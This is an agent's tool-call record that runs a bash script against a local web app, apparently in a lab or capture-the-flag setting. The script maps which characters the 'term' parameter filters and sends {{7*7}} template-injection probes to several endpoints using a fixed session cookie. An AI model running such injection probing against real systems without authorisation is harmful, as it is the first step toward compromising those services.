# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nB='http://127.0.0.1:32932'\necho '=== char filter map on term ==='\nfor ch in '{' '}' '$' '\u003c' '\u003e' '%' \"'\" '\"' '_' '[' ']' '.' '|' '(' ')' '+' '*' '/' ';' ':' '#' '\u0026' '=' 'a' '1' ' ' '`' '\\\\' '\\n'; do\n  enc=$(python3 -c \"import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))\" \"a${ch}b\" 2\u003e/dev/null)\n  code=$(curl -s -o /tmp/c.txt -w '%{http_code}' \"$B/amortization?term=$enc\" -H \"Cookie: $C\")\n  msg=$(head -c 60 /tmp/c.txt | tr -d '\\n')\n  echo \"[$ch] -\u003e $code | $msg\"\ndone\necho '=== filter on other params ==='\nfor q in 'x=%7B%7B7%2A7%7D%7D' 'name=%7B%7B7%2A7%7D%7D'; do\n  code=$(curl -s -o /tmp/c2.txt -w '%{http_code}' \"$B/amortization?term=3\u0026$q\" -H \"Cookie: $C\"); echo \"$q -\u003e $code $(head -c 60 /tmp/c2.txt|tr -d '\\n')\"\ndone\ncode=$(curl -s -o /tmp/c3.txt -w '%{http_code}' \"$B/home?x=%7B%7B7%2A7%7D%7D\" -H \"Cookie: $C\"); echo \"home?x -\u003e $code $(head -c 60 /tmp/c3.txt|tr -d '\\n')\"","timeout":60},"identifier":"map_char_filter"}
```

